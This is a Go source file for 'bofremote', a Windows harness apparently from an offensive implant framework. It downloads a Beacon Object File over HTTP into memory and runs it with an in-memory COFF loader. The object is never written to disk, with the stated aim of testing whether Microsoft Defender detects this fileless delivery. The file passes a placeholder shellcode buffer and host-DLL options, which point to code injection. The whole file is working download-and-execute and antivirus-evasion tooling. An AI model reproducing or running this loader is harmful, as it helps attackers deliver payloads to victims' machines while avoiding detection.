//go:build windows

// Command bofremote measures whether the FILELESS delivery path is detected.
//
// WHY THIS HARNESS EXISTS. `cmd/phantomprobe` embeds the BOF object in its own
// binary, and Defender deleted that binary on write (ThreatID 2147931720). That
// tells us a static signature fired on a file — it does NOT tell us anything
// about the path an operator actually uses, where:
//
//	the BOF object arrives OVER THE NETWORK, in memory,
//	is mapped and executed by the pure-Go in-memory COFF loader,
//	and never exists as a file on the target at any point.
//
// So this harness reproduces that shape as closely as a standalone program can:
// it fetches the object over HTTP into a []byte and hands it straight to
// bof.Run. Nothing is written to disk.
//
// WHAT IT IS NOT. It is not the rascal. The real path carries the object over
// the signed, Noise-encrypted mesh rather than plain HTTP, and the rascal is a
// long-lived process with a very different static surface. This harness is
// STRUCTURALLY identical where it matters for this question — network-sourced
// bytes, in-memory loader, no file — and different everywhere else, which is
// stated rather than glossed because the distinction is the whole point of the
// measurement.
//
//	bofremote.exe http://192.168.64.1:8099/phantom.coff.x64.o probe
//
// Same posture as cmd/phantomprobe: a verification harness, not a product.
package main

import (
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"time"

	"internal/sync-mesh/pkg/bof"
	"internal/sync-mesh/pkg/bof/phantombof"
)

func main() {
	if len(os.Args) < 2 {
		fmt.Fprintln(os.Stderr, "usage: bofremote <url-of-coff-object> [mode] [exec] [host-dll]")
		os.Exit(2)
	}
	url := os.Args[1]
	mode := phantombof.ModeProbe
	if len(os.Args) > 2 {
		mode = strings.ToLower(os.Args[2])
	}
	exec := len(os.Args) > 3 && strings.EqualFold(os.Args[3], "exec")
	host := ""
	if len(os.Args) > 4 {
		host = os.Args[4]
	}

	if !bof.LoaderActive {
		fmt.Fprintln(os.Stderr, "the COFF loader is not compiled into this build")
		os.Exit(1)
	}

	// ── the object arrives over the wire, into memory ──
	cl := &http.Client{Timeout: 60 * time.Second}
	resp, err := cl.Get(url)
	if err != nil {
		fmt.Fprintf(os.Stderr, "fetch: %v\n", err)
		os.Exit(1)
	}
	defer resp.Body.Close()
	obj, err := io.ReadAll(resp.Body)
	if err != nil {
		fmt.Fprintf(os.Stderr, "read: %v\n", err)
		os.Exit(1)
	}
	fmt.Printf("bofremote — fetched %d bytes from %s (never written to disk)\n", len(obj), url)
	fmt.Printf("            mode=%s exec=%v host=%s\n", mode, exec,
		map[bool]string{true: "(search System32)", false: host}[host == ""])

	payload := make([]byte, 256)
	payload[0] = 0xC3
	for i := 1; i < len(payload); i++ {
		payload[i] = 0x90
	}

	bof.ResetOutput()
	res := bof.Run(obj, "go", phantombof.Args(mode, payload, exec, host))
	out := res.Output
	if out == "" {
		out = bof.GetOutput()
	}
	for _, m := range []string{"[*] ", "[+] ", "[-] ", "[!] "} {
		out = strings.ReplaceAll(out, m, "\n"+m)
	}
	fmt.Println(strings.TrimSpace(out))
	if res.Err != nil {
		fmt.Fprintf(os.Stderr, "Run: %v\n", res.Err)
		os.Exit(1)
	}
	if strings.Contains(out, "[-]") {
		os.Exit(1)
	}
}
